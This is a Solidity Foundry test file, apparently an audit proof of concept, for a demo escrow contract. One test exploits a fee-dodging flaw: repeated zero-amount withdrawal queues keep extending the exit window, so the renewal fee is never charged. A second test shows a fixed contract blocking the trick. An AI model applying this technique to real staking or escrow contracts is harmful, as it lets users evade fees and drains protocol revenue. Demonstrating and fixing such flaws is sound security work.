// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test} from "forge-std/Test.sol";
import {MockToken} from "../src/mocks/MockToken.sol";
import {DemoEscrow} from "../src/DemoEscrow.sol";
import {FixedEscrow} from "../src/fixed/FixedEscrow.sol";

/// @title FeeWindowDodge.t.sol
/// @notice PoC: a zero-amount queue call shifts the exit window forever, so
///         the renewal fee is never charged (vulnerable). The fixed escrow
///         blocks zero-amount queues, blocks window extension, and settles
///         any lapsed fee before opening a new window.
contract FeeWindowDodgeTest is Test {
    MockToken internal token;
    DemoEscrow internal vuln;
    FixedEscrow internal fixedEscrow;

    address internal alice = address(0xA11CE);
    address internal bob = address(0xB0B);

    uint256 internal constant STAKE = 1_000e18;
    uint256 internal constant QUEUE = 100e18;

    function setUp() public {
        token = new MockToken("Demo Token", "DEMO");
        vuln = new DemoEscrow(token);
        fixedEscrow = new FixedEscrow(token);

        token.mint(alice, STAKE);
        token.mint(bob, STAKE);

        vm.startPrank(alice);
        token.approve(address(vuln), type(uint256).max);
        token.approve(address(fixedEscrow), type(uint256).max);
        vm.stopPrank();

        vm.startPrank(bob);
        token.approve(address(vuln), type(uint256).max);
        vm.stopPrank();
    }

    function testFeeDodge() public {
        // Alice stakes and queues a real withdrawal.
        vm.startPrank(alice);
        vuln.stake(STAKE);
        vuln.queueWithdrawal(QUEUE);
        uint256 firstWindowEnd = vuln.windowEnd(alice);

        // Just before each window ends, she re-queues with ZERO amount.
        // Each call silently shifts the window 7 more days — no fee, ever.
        for (uint256 i = 0; i < 10; i++) {
            vm.warp(vuln.windowEnd(alice) - 1);
            vuln.queueWithdrawal(0);
            assertGt(vuln.windowEnd(alice), firstWindowEnd);
        }
        vm.stopPrank();

        // The keeper path has nothing to charge: the window never lapsed.
        assertEq(vuln.chargeRenewalFee(alice), 0);
        assertEq(vuln.totalFeesCollected(), 0);

        // She finally withdraws the full queued amount, fee-free.
        vm.startPrank(alice);
        vuln.queueWithdrawal(QUEUE);
        uint256 before = token.balanceOf(alice);
        vuln.executeWithdrawal();
        vm.stopPrank();

        assertEq(token.balanceOf(alice) - before, QUEUE);
        assertEq(vuln.totalFeesCollected(), 0);
        assertEq(vuln.balanceOf(alice), STAKE - QUEUE); // nothing was ever charged

        // Control: the fee DOES exist. Bob waits out one window without dodging.
        vm.startPrank(bob);
        vuln.stake(STAKE);
        vuln.queueWithdrawal(QUEUE);
        vm.stopPrank();
        vm.warp(block.timestamp + 7 days + 1);
        uint256 expectedFee = (STAKE * 5) / 10_000; // 0.5e18
        assertEq(vuln.chargeRenewalFee(bob), expectedFee);
        assertEq(vuln.totalFeesCollected(), expectedFee);
    }

    function testFixBlocksDodge() public {
        vm.startPrank(alice);
        fixedEscrow.stake(STAKE);
        fixedEscrow.queueWithdrawal(QUEUE);

        // Zero-amount queue: reverts.
        vm.warp(fixedEscrow.windowEnd(alice) - 1);
        vm.expectRevert("FixedEscrow: amount is zero");
        fixedEscrow.queueWithdrawal(0);

        // Re-queueing while the window is active: reverts (no extension).
        vm.expectRevert("FixedEscrow: window already active");
        fixedEscrow.queueWithdrawal(QUEUE);
        vm.stopPrank();

        // Let the window lapse, then queue again: the lapsed fee is settled
        // FIRST, before the new window opens.
        uint256 end = fixedEscrow.windowEnd(alice);
        vm.warp(end + 1); // just past the window end
        uint256 expectedFee = (STAKE * 5) / 10_000; // 0.5e18
        vm.prank(alice);
        fixedEscrow.queueWithdrawal(QUEUE);
        assertEq(fixedEscrow.totalFeesCollected(), expectedFee);
        assertEq(fixedEscrow.balanceOf(alice), STAKE - expectedFee);

        // The withdrawal itself still works in full.
        uint256 before = token.balanceOf(alice);
        vm.prank(alice);
        fixedEscrow.executeWithdrawal();
        assertEq(token.balanceOf(alice) - before, QUEUE);
        assertEq(fixedEscrow.balanceOf(alice), STAKE - expectedFee - QUEUE);
    }
}
